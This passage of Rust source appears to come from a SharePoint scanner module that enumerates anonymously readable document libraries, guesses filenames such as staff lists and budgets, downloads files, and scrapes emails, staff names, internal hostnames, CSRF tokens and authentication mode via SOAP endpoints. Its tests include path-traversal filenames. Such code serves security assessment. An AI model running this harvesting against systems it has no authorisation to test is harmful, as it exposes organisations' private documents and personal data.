                            safe_doc_url, content_length
                        )
                        .green()
                    );

                    // Download if requested
                    if download_files && !output_dir.is_empty() {
                        ctx.rate_limit(&normalized).await;
                        if let Some(actual_len) =
                            download_document(&client, doc_url, doc_url, &output_dir).await
                        {
                            total_bytes = total_bytes
                                .saturating_sub(content_length)
                                .saturating_add(actual_len);
                        }
                    }
                } else {
                    crate::mprintln!("{}", format!("[*] {}: {}", safe_doc_url, status).dimmed());
                }
            }
            Err(e) => {
                crate::mprintln!("{}", format!("[-] {}: {}", safe_doc_url, e).dimmed());
            }
        }
    }

    // Also try some common filename patterns in accessible libraries
    let common_filenames = &[
        "Policy.pdf",
        "Procedure.pdf",
        "Tender.pdf",
        "Notice.pdf",
        "Annual_Report.pdf",
        "Budget.xlsx",
        "Contacts.xlsx",
        "Staff_List.xlsx",
        "Organogram.pdf",
        "Bid.pdf",
    ];

    for lib_path in &accessible_libraries {
        if ctx.is_cancelled() {
            break;
        }
        for filename in common_filenames {
            if ctx.is_cancelled() {
                break;
            }
            ctx.rate_limit(&normalized).await;

            let file_url = format!("{}{}{}", base_url, lib_path, filename);
            if all_doc_urls.contains(&file_url) {
                continue;
            }

            let safe_file_url = crate::utils::sanitize::scrub_stored_text(&file_url);
            match client.head(&file_url).send().await {
                Ok(resp)
                    if resp.status().is_success()
                        && !is_likely_login_redirect(&resp)
                        && !is_html_response(&resp) =>
                {
                    let content_length =
                        crate::utils::header_string(resp.headers(), "content-length")
                            .parse::<u64>()
                            .unwrap_or(0);

                    total_docs += 1;
                    total_bytes = total_bytes.saturating_add(content_length);
                    all_doc_urls.push(file_url.clone());

                    crate::mprintln!(
                        "{}",
                        format!("[+] FOUND: {} ({} bytes)", safe_file_url, content_length).green()
                    );

                    if download_files && !output_dir.is_empty() {
                        ctx.rate_limit(&normalized).await;
                        if let Some(actual_len) =
                            download_document(&client, &file_url, filename, &output_dir).await
                        {
                            total_bytes = total_bytes
                                .saturating_sub(content_length)
                                .saturating_add(actual_len);
                        }
                    }
                }
                Ok(resp) => {
                    crate::mprintln!(
                        "{}",
                        format!("[*] {}: {}", safe_file_url, resp.status()).dimmed()
                    );
                }
                Err(e) => {
                    crate::mprintln!("{}", format!("[-] {}: {}", safe_file_url, e).dimmed());
                }
            }
        }
    }

    crate::mprintln!();

    // ================================================================
    // PHASE 4: Extract metadata
    // ================================================================
    crate::mprintln!("{}", "[Phase 4] Extracting metadata...".bold().cyan());

    // Scan additional pages for metadata if we haven't already
    let metadata_pages = &[
        "/_layouts/viewlsts.aspx",
        "/_layouts/settings.aspx",
        "/default.aspx",
        "/Pages/default.aspx",
        "/SitePages/Home.aspx",
        "/_layouts/people.aspx",
    ];

    for page in metadata_pages {
        if ctx.is_cancelled() {
            break;
        }
        ctx.rate_limit(&normalized).await;

        let page_url = format!("{}{}", base_url, page);
        match client.get(&page_url).send().await {
            Ok(resp) if resp.status().is_success() && !is_likely_login_redirect(&resp) => {
                if let Some(body) = read_body_or_debug(resp, page).await {
                    crate::mprintln!("{}", format!("[+] {} accessible", page).green());
                    collect_page_metadata(
                        &body,
                        &mut all_emails,
                        &mut all_names,
                        &mut all_digests,
                        &mut all_hostnames,
                    );
                }
            }
            Ok(resp) => {
                tracing::debug!("metadata page {} returned {}", page, resp.status());
            }
            Err(e) => {
                tracing::debug!("metadata page {} failed: {e}", page);
            }
        }
    }

    // Report extracted metadata
    if !all_emails.is_empty() {
        crate::mprintln!("{}", "[+] Extracted email addresses:".green().bold());
        for email in &all_emails {
            crate::mprintln!("    {}", email.yellow());
        }
        outcome.findings.push(Finding {
            target: target.to_string(),
            kind: FindingKind::Note,
            message: format!("Email addresses extracted: {}", all_emails.join(", ")),
            data: Some(serde_json::json!({ "emails": all_emails })),
        });
    }

    if !all_names.is_empty() {
        crate::mprintln!("{}", "[+] Extracted staff names:".green().bold());
        for name in &all_names {
            crate::mprintln!("    {}", name.yellow());
        }
        outcome.findings.push(Finding {
            target: target.to_string(),
            kind: FindingKind::Note,
            message: format!("Staff names extracted: {}", all_names.join(", ")),
            data: Some(serde_json::json!({ "names": all_names })),
        });
    }

    if !all_digests.is_empty() {
        crate::mprintln!("{}", "[+] Form Digest (CSRF) tokens found:".green().bold());
        for digest in &all_digests {
            crate::mprintln!("    {}", digest.yellow());
        }
        outcome.findings.push(Finding {
            target: target.to_string(),
            kind: FindingKind::Vulnerable,
            message: format!(
                "Form Digest CSRF tokens exposed anonymously ({} found)",
                all_digests.len()
            ),
            data: Some(serde_json::json!({ "digests": all_digests })),
        });
    }

    if !all_hostnames.is_empty() {
        crate::mprintln!("{}", "[+] Internal hostnames leaked:".green().bold());
        for host in &all_hostnames {
            crate::mprintln!("    {}", host.yellow());
        }
        outcome.findings.push(Finding {
            target: target.to_string(),
            kind: FindingKind::Note,
            message: format!("Internal hostnames leaked: {}", all_hostnames.join(", ")),
            data: Some(serde_json::json!({ "hostnames": all_hostnames })),
        });
    }

    crate::mprintln!();

    // ================================================================
    // PHASE 5: SOAP Information Gathering
    // ================================================================
    if !ctx.is_cancelled() {
        crate::mprintln!(
            "{}",
            "[Phase 5] SOAP information gathering...".bold().cyan()
        );

        // sitedata.asmx GetSiteUrl
        ctx.rate_limit(&normalized).await;
        let soap_body = SOAP_GET_SITE_URL.replace("{url}", &escaped_base_url);
        match client
            .post(&sitedata_url)
            .header("Content-Type", "text/xml; charset=utf-8")
            .header(
                "SOAPAction",
                "http://schemas.microsoft.com/sharepoint/soap/GetSiteUrl",
            )
            .body(soap_body)
            .send()
            .await
        {
            Ok(resp) if resp.status().is_success() => {
                if let Some(body) = read_body_or_debug(resp, "SOAP GetSiteUrl").await
                    && (body.contains("<GetSiteUrlResult>") || body.contains("<siteUrl>"))
                {
                    crate::mprintln!("{}", "[+] SOAP GetSiteUrl accessible".green());
                    outcome.findings.push(Finding {
                        target: target.to_string(),
                        kind: FindingKind::Note,
                        message: "SOAP GetSiteUrl accessible anonymously - URL structure leaked"
                            .to_string(),
                        data: Some(serde_json::json!({
                            "endpoint": format!("{}/_vti_bin/sitedata.asmx", base_url),
                            "operation": "GetSiteUrl"
                        })),
                    });
                }
            }
            Ok(resp) => {
                crate::mprintln!(
                    "{}",
                    format!("[*] SOAP GetSiteUrl: {}", resp.status()).dimmed()
                );
            }
            Err(e) => {
                tracing::debug!("SOAP GetSiteUrl failed: {e}");
                crate::mprintln!("{}", "[*] SOAP GetSiteUrl: not accessible".dimmed());
            }
        }

        // webs.asmx WebUrlFromPageUrl
        if !ctx.is_cancelled() {
            ctx.rate_limit(&normalized).await;
            let webs_url = format!("{}/_vti_bin/webs.asmx", base_url);
            let soap_body = SOAP_WEB_URL_FROM_PAGE
                .replace("{url}", &format!("{}/default.aspx", escaped_base_url));
            match client
                .post(&webs_url)
                .header("Content-Type", "text/xml; charset=utf-8")
                .header(
                    "SOAPAction",
                    "http://schemas.microsoft.com/sharepoint/soap/WebUrlFromPageUrl",
                )
                .body(soap_body)
                .send()
                .await
            {
                Ok(resp) if resp.status().is_success() => {
                    if let Some(body) = read_body_or_debug(resp, "SOAP WebUrlFromPageUrl").await
                        && body.contains("<WebUrlFromPageUrlResult>")
                    {
                        crate::mprintln!("{}", "[+] SOAP WebUrlFromPageUrl accessible".green());
                        outcome.findings.push(Finding {
                            target: target.to_string(),
                            kind: FindingKind::Note,
                            message: "SOAP WebUrlFromPageUrl accessible - URL resolution available anonymously".to_string(),
                            data: Some(serde_json::json!({
                                "endpoint": webs_url,
                                "operation": "WebUrlFromPageUrl"
                            })),
                        });
                    }
                }
                Ok(resp) => {
                    crate::mprintln!(
                        "{}",
                        format!("[*] SOAP WebUrlFromPageUrl: {}", resp.status()).dimmed()
                    );
                }
                Err(e) => {
                    tracing::debug!("SOAP WebUrlFromPageUrl failed: {e}");
                    crate::mprintln!("{}", "[*] SOAP WebUrlFromPageUrl: not accessible".dimmed());
                }
            }
        }

        // Authentication.asmx Mode
        if !ctx.is_cancelled() {
            ctx.rate_limit(&normalized).await;
            let auth_url = format!("{}/_vti_bin/Authentication.asmx", base_url);
            match client
                .post(&auth_url)
                .header("Content-Type", "text/xml; charset=utf-8")
                .header(
                    "SOAPAction",
                    "http://schemas.microsoft.com/sharepoint/soap/Mode",
                )
                .body(SOAP_AUTH_MODE)
                .send()
                .await
            {
                Ok(resp) => {
                    let status = resp.status();
                    if status.is_success() {
                        if let Some(body) =
                            read_body_or_debug(resp, "Authentication.asmx Mode").await
                        {
                            crate::mprintln!(
                                "{}",
                                "[+] Authentication.asmx Mode accessible".green()
                            );
                            // Extract auth mode
                            let mode = if body.contains("Windows") {
                                "Windows"
                            } else if body.contains("Forms") {
                                "Forms"
                            } else if body.contains("None") {
                                "None"
                            } else {
                                "Unknown"
                            };
                            crate::mprintln!("{}", format!("    Auth mode: {}", mode).green());
                            outcome.findings.push(Finding {
                                target: target.to_string(),
                                kind: FindingKind::Note,
                                message: format!(
                                    "Authentication mode disclosed: {} (via Authentication.asmx)",
                                    mode
                                ),
                                data: Some(serde_json::json!({
                                    "endpoint": auth_url,
                                    "mode": mode
                                })),
                            });
                        }
                    } else {
                        crate::mprintln!(
                            "{}",
                            format!("[*] Authentication.asmx Mode: {}", status).dimmed()
                        );
                    }
                }
                Err(e) => {
                    crate::mprintln!(
                        "{}",
                        format!("[-] Authentication.asmx error: {}", e).dimmed()
                    );
                }
            }
        }
    }

    crate::mprintln!();

    // ================================================================
    // SUMMARY
    // ================================================================
    let total_mib = bytes_to_mib(total_bytes);
    crate::mprintln!("{}", "=== Summary ===".bold());
    crate::mprintln!(
        "{}",
        format!(
            "  SharePoint version: {}",
            if sp_version.is_empty() {
                "Unknown"
            } else {
                &sp_version
            }
        )
        .cyan()
    );
    crate::mprintln!(
        "{}",
        format!("  Accessible libraries: {}", accessible_libraries.len()).cyan()
    );
    crate::mprintln!("{}", format!("  Documents found: {}", total_docs).cyan());
    crate::mprintln!(
        "{}",
        format!("  Total data: {:.1} MB ({} bytes)", total_mib, total_bytes).cyan()
    );
    crate::mprintln!(
        "{}",
        format!("  Emails extracted: {}", all_emails.len()).cyan()
    );
    crate::mprintln!("{}", format!("  Staff names: {}", all_names.len()).cyan());
    crate::mprintln!(
        "{}",
        format!("  Internal hostnames: {}", all_hostnames.len()).cyan()
    );
    crate::mprintln!("{}", format!("  CSRF tokens: {}", all_digests.len()).cyan());
    crate::mprintln!();

    // Primary finding: document harvesting
    if total_docs > 0 {
        let safe_doc_urls: Vec<String> = all_doc_urls
            .iter()
            .map(|u| crate::utils::sanitize::scrub_stored_text(u))
            .collect();
        outcome.findings.push(Finding {
            target: target.to_string(),
            kind: FindingKind::Vulnerable,
            message: format!(
                "Anonymous document harvesting: {} documents ({:.1} MB) accessible from {} libraries",
                total_docs,
                total_mib,
                accessible_libraries.len()
            ),
            data: Some(serde_json::json!({
                "total_documents": total_docs,
                "total_bytes": total_bytes,
                "libraries": accessible_libraries,
                "document_urls": safe_doc_urls,
            })),
        });
    }

    if accessible_libraries.is_empty() && total_docs == 0 && outcome.findings.is_empty() {
        crate::mprintln!("{}", "  No anonymous access detected.".green());
    }

    Ok(outcome)
}

crate::register_native_module!(
    crate::module::Category::Scanners,
    "sharepoint_doc_harvest",
    native
);

#[cfg(test)]
mod tests {
    use super::{
        bytes_to_mib, extract_doc_links, extract_emails, extract_staff_names, looks_internal,
        sanitize_download_filename,
    };

    #[test]
    fn traversal_filenames_are_neutralized() {
        let s1 = sanitize_download_filename("../../etc/cron.d/x");
        assert_eq!(s1.as_deref(), Some("x")); // audit-allow: test
        let s2 = sanitize_download_filename("https://h/a/b/report.pdf?x=1");
        assert_eq!(s2.as_deref(), Some("report.pdf")); // audit-allow: test
        let s3 = sanitize_download_filename("..\\..\\evil.exe");
        assert_eq!(s3.as_deref(), Some("evil.exe")); // audit-allow: test
        assert_eq!(sanitize_download_filename(".."), None); // audit-allow: test
        assert_eq!(sanitize_download_filename(""), None); // audit-allow: test
        assert_eq!(sanitize_download_filename("/"), None); // audit-allow: test
    }

    #[test]
    fn extractors_handle_utf8_and_variants_safely() {
        let emails = extract_emails("contact alice.smith@corp.local and bad@@host.com");
        assert_eq!(emails, vec!["alice.smith@corp.local"]); // audit-allow: test

        let names = extract_staff_names("author\":\"José García-López López\", \"Editor\":\"Bob\"");
        assert!(names.is_empty() || names.iter().all(|n| n.contains(' '))); // audit-allow: test

        // Ensure multi-byte UTF-8 beyond 60 bytes without delimiters does not panic.
        let utf8_no_delim = format!("author\":\"{}", "é".repeat(50));
        let utf8_names = extract_staff_names(&utf8_no_delim);
        assert!(utf8_names.is_empty()); // audit-allow: test

        assert!(looks_internal("intranet.corp")); // audit-allow: test
        assert!(!looks_internal("example.com")); // audit-allow: test

        let links = extract_doc_links(
            r#"<a href="/Docs/a.pdf">A</a><a href='/Docs/b.xlsx'>B</a>"#,
            "https://sp.example",
        );
        let expected = vec![
            "https://sp.example/Docs/a.pdf",
            "https://sp.example/Docs/b.xlsx",
        ];
        assert_eq!(links, expected); // audit-allow: test
    }

    #[test]
    fn bytes_to_mib_scales_small_and_large() {
        assert!((bytes_to_mib(1_048_576) - 1.0).abs() < 1e-6); // audit-allow: test
        assert!((bytes_to_mib(5_368_709_120) - 5120.0).abs() < 0.1); // audit-allow: test
    }
}
